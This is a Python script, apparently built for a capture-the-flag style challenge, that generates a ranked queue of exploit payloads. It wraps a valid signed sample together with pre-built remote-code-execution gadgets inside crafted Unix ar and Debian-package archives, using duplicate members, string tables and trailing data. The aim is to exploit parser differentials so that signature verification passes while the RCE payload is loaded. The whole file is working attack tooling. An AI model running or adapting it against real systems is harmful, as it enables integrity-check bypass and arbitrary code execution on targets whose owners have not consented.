#!/usr/bin/env python3
"""Build a compact queue for Unix ar and Debian-package parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import io
import json
import re
import sys
import tarfile
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ar-deb-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown ar/deb value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def ar_header(name: bytes, size: int, mode: int = 0o100644) -> bytes:
    if len(name) > 16:
        raise ValueError(f"ar header name too long: {name!r}")
    return b"".join(
        [
            name.ljust(16, b" "),
            b"0".ljust(12, b" "),
            b"0".ljust(6, b" "),
            b"0".ljust(6, b" "),
            oct(mode)[2:].encode("ascii").ljust(8, b" "),
            str(size).encode("ascii").ljust(10, b" "),
            b"`\n",
        ]
    )


def ar_blob(entries: list[tuple[bytes, bytes]]) -> bytes:
    out = bytearray(b"!<arch>\n")
    for name, data in entries:
        out.extend(ar_header(name, len(data)))
        out.extend(data)
        if len(data) % 2:
            out.extend(b"\n")
    return bytes(out)


def bsd_entry(name: str, data: bytes) -> tuple[bytes, bytes]:
    name_bytes = name.encode("utf-8")
    return f"#1/{len(name_bytes)}".encode("ascii"), name_bytes + data


def gnu_ar_blob(named_data: list[tuple[str, bytes]]) -> bytes:
    table = bytearray()
    offsets: list[int] = []
    for name, _data in named_data:
        offsets.append(len(table))
        table.extend(name.encode("utf-8") + b"/\n")
    entries: list[tuple[bytes, bytes]] = [(b"//", bytes(table))]
    for offset, (_name, data) in zip(offsets, named_data):
        entries.append((f"/{offset}".encode("ascii"), data))
    return ar_blob(entries)


def tar_blob(entries: list[tuple[str, bytes]]) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mtime = 0
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(data))
    return out.getvalue()


def make_ar(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "simple_members":
        entries = [(f"save{idx}.bak/".encode("ascii"), text) for idx, text in enumerate(texts)]
        return ar_blob(entries)
    if container_kind == "duplicate_members":
        return ar_blob([(b"save.bak/", text) for text in texts])
    if container_kind == "bsd_long_names":
        entries = [bsd_entry(f"very/long/path/save{idx}.bak", text) for idx, text in enumerate(texts)]
        return ar_blob(entries)
    if container_kind == "gnu_string_table":
        return gnu_ar_blob([(f"very/long/path/save{idx}.bak", text) for idx, text in enumerate(texts)])
    if container_kind == "symbol_table_prefix":
        entries = [(b"/", b"\x00\x00\x00\x00")]
        entries.extend((f"save{idx}.bak/".encode("ascii"), text) for idx, text in enumerate(texts))
        return ar_blob(entries)
    if container_kind == "debian_package":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        control = tar_blob([("control", first[0]), ("metadata", b"Package: cucumber\nVersion: 1\n")])
        data = tar_blob([(f"./save{idx}.bak", text) for idx, text in enumerate(rest)])
        return ar_blob([(b"debian-binary/", b"2.0\n"), (b"control.tar/", control), (b"data.tar/", data)])
    if container_kind == "trailing_blob":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        return ar_blob([(b"save.bak/", first[0])]) + b"\n".join(rest)
    raise ValueError(f"unknown ar/deb container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"simple_members", "duplicate_members", "gnu_string_table", "debian_package"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1200
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_ar(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "simple_members",
        "duplicate_members",
        "bsd_long_names",
        "gnu_string_table",
        "symbol_table_prefix",
        "debian_package",
        "trailing_blob",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "ar_valid_then_rce_members", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "ar_rce_then_valid_members", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "ar_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "ar_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "ar_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "ar_full_inner_valid_then_rce_members", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "ar_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "ar_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "ar_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ar_deb_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ar_deb",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Unix ar and Debian-package member structures to target archive member selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_ar_deb_rank"] = idx
        rec["inner_ar_deb_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
